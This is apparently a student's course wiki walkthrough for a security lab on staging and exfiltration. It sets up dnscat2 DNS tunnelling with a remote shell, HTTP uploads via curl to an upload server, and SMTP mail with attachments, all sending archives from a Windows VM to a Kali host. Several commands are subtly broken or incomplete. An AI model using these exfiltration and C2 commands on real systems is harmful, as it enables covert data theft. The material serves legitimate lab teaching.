## [Main Doc😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-4-%E2%80%90-Staging-and-Exfiltration)

<img width="631" height="145" alt="image" src="https://github.com/user-attachments/assets/c5049554-5b38-41ff-99aa-4678b14e7207" />

***
# 🌹Background🌹 
Standard exfiltration over HTTP or Meterpreter's download channel can be detected by monitoring outbound connections to unusual ports or IPs. Non-standard protocol exfiltration hides data in traffic that firewalls and IDS systems typically allow.

**Common Non-Standard Exfiltration Methods:**

| Protocol | How It Works | Detection Difficulty | 
| -- | -- | -- | 
| ICMP | Data is encoded in the payload field of ping packets. Tools like ptunnel or icmpsh tunnel TCP traffic over ICMP. | High - many firewalls allow |  ICMP for network diagnostics | 
| DNS | Data is encoded in DNS queries (subdomain labels) or responses. Tools like dnscat2 or iodine create tunnels over DNS. | Medium - requires DNS traffic inspection to detect
| SMTP | Data is sent as email attachments or embedded in email bodies. | Low-Medium - email filtering may catch this
| HTTP/HTTPS | Data is hidden in HTTP headers, cookies, or POST bodies to look like normal web traffic. | Low - but harder to distinguish from legitimate web traffic |

# 🌲Your Task🌲
    1. Research two non-standard exfiltration methods (choose from ICMP, DNS, SMTP, or others)
    2. Set up the tools on your C2 server - the tools may already be on Kali like dnscat2
    3. Exfiltrate one of your archives from the Windows VM to your Kali server using each method
    4. Decompress the exfiltrated archive and verify the contents are readable by showing the contents of 1 file


## 🌹DNS🌹
### ⚡How do attackers use DNS data exfiltration?⚡
* DNS data exfiltration is a method used by hackers to extract data by exploiting the Domain Name Service (DNS). They do this by removing confidential data and embedding it inside a DNS packet. DNS packets for the most part don't trigger firewalls so it can easily leave the organizations networks through these DNS packets. 


### ⚡Setting up DNScat2 on Kali and Windows⚡
* **KALI VM**: Download DNScat2 with the following command:
   * `sudo apt install dnscat2`
<img width="515" height="254" alt="image" src="https://github.com/user-attachments/assets/b624c99f-f447-4dc6-85e7-633cb5448621" />

***

* **KALI VM**: Start the DNScat2 Server. Keep a note of the secret key it generates because you will need it for the client server.
   * `sudo dnscat2-server`

***

<img width="894" height="390" alt="image" src="https://github.com/user-attachments/assets/67978f32-141e-4bb2-9441-d5c6594301c2" />

***


* **Windows VM**: Download DNScat2 using PowerShell and the following command: 
   * `Invoke-WebRequest -Uri "https://downloads.skullsecurity.org/dnscat2/dnscat2-v0.07-client-win32.zip" -OutFile "C:\temp\dnscat2.zip"`
<img width="727" height="166" alt="image" src="https://github.com/user-attachments/assets/5f120986-55d8-40d1-ba12-e9f027c62041" />

***


* **Windows VM**: Run dnscat2 on Windows: 
   * `dnscat2.exe --secret=<your_secret_key> 10.0.17.49`
   * My command here did not work.
<img width="636" height="203" alt="image" src="https://github.com/user-attachments/assets/6b4a70aa-d9d9-4723-867d-0a7266fd5e19" />

### Troubleshooting🔨 
* Windows dns2cat was corrupt so we are going to use the docker version:
* KALI VM: 
   * `sudo apt update`
   * `sudo apt install docker.io`
   * `sudo docker run --rm -ti --privileged -p 53:53/udp -e DOMAIN_NAME="your_domain_name" --name dnscat2 arno0x0x/dnscat2`

* Note your secret key and save it to a file on Kali named key.txt
   * `echo <secret key> key.txt`

* Start up your listener on kali 
   * `python3 -m 8000`

* Curl the file to your windows machine: 
   * `curl http://10.0.17.xx:8000/key.txt`

* **KALI VM**: View sessions and interact with session 1:
   * `sessions`
   * `session -i 1`


### ⚡Exfiltrating the File via DNS⚡
* **KALI VM**: Open a DNS tunnel to the windows machine:
   * `shell`

* **KALI VM**: Since they were already archived, all we have to do is exfiltrate them over: 
   * `download C:\temp\archives\enum_out.tar.gz /tmp/` 

* Steps if they weren't archived already: 
* **KALI VM**: Now that we are in our Windows box, exfiltrate one of the archive files:  
   * `Compress-Archive C:\temp\archives\* C:\temp\archives\exfil.zip`

* **KALI VM**: download the 
   * download C:\temp\archives\exfil.zip /tmp

## 🌹HTTP🌹
### ⚡How do attackers use HTTP data exfiltration?⚡
* Attackers use HTTP data exfiltration to steal sensitive information from a compromised network by hiding stolen data inside standard, everyday web traffic.


### ⚡Kali⚡

* `sudo apt update && sudo apt install pipx -y`
<img width="357" height="182" alt="image" src="https://github.com/user-attachments/assets/f8c97039-6827-43b8-ba5d-8b2ee469b738" />

***

* `pipx install uploadserver`
* `cd ~/Desktop`
* `uploadserver 8080`
<img width="359" height="182" alt="image" src="https://github.com/user-attachments/assets/0d2714bd-1187-4e23-8ac1-efd0d327e537" />


### ⚡Windows⚡
* `curl.exe -X POST http://10.0.17.41:8080/upload -F "files=@C:\temp\archives\enum_out.tar.gz"`
* `curl.exe -X POST http://10.0.17.41:8080/upload -F "files=@C:\temp\archives\enum_out_7z.zip"`
* `curl.exe -X POST http://10.0.17.41:8080/upload -F "files=@C:\temp\archives\enum_out_pscompress.zip"`
* `curl.exe -X POST http://10.0.17.39:8080/upload -F "files=@C:\temp\archives\enum_output.cab"`

<img width="703" height="163" alt="image" src="https://github.com/user-attachments/assets/d94b2e8a-9f91-43c6-868e-2c2a80845a08" />


### ⚡Kali⚡
* Make sure that the files are readable: 

<img width="597" height="141" alt="image" src="https://github.com/user-attachments/assets/76aa63ad-d268-4a30-81e3-0d82de8439b3" />

***

<img width="729" height="490" alt="image" src="https://github.com/user-attachments/assets/7fbae756-c837-4b8c-92e8-0910739e7b9e" />

## 🌹SMTP🌹 
### ⚡How do attackers use SMTP data exfiltration?⚡
* Attackers use Simple Mail Transfer Protocol AKA SMTP data exfiltration by packaging stolen files, keystrokes, or credentials into outgoing emails and sending them to an external, attacker-controlled inbox.

### ⚡Kali⚡ 
1. Install the SMTP server onto your system: 
   * `sudo apt install python3-aiosmtpd -y`

2. Paste the receiver script:
   * [Script](url)

3. Run the receiver script: 
   * `python3 /home/champuser/Desktop/smtp_receiver.py`

### ⚡Windows⚡ 
4. Send the attatchments as a ps1 file using PowerShell Send-MailMessage software: 
   * `Send-MailMessage -From "champuser@lab.local" -To "kali@lab.local" -Subject "Exfiltrated Archives" -Body "All files attached" -Attachments "C:\temp\archives\enum_out.tar.gz","C:\temp\archives\enum_out_7z.zip","C:\temp\archives\enum_out_pscompress.zip","C:\temp\archives\enum_out.cab" -SmtpServer 10.0.17.49 -Port 25`




# Resources: 
* [Invisible Data Exfiltration Paths](https://www.threatngsecurity.com/glossary/invisible-data-exfiltration-paths)
* [What is DNS Data Exfiltration](https://www.akamai.com/glossary/what-is-dns-data-exfiltration)
* [DNS Tunneling In Action](https://www.youtube.com/watch?v=XKYFbwdka5U)
* [Command and Control – DNS](https://pentestlab.blog/tag/dnscat2/)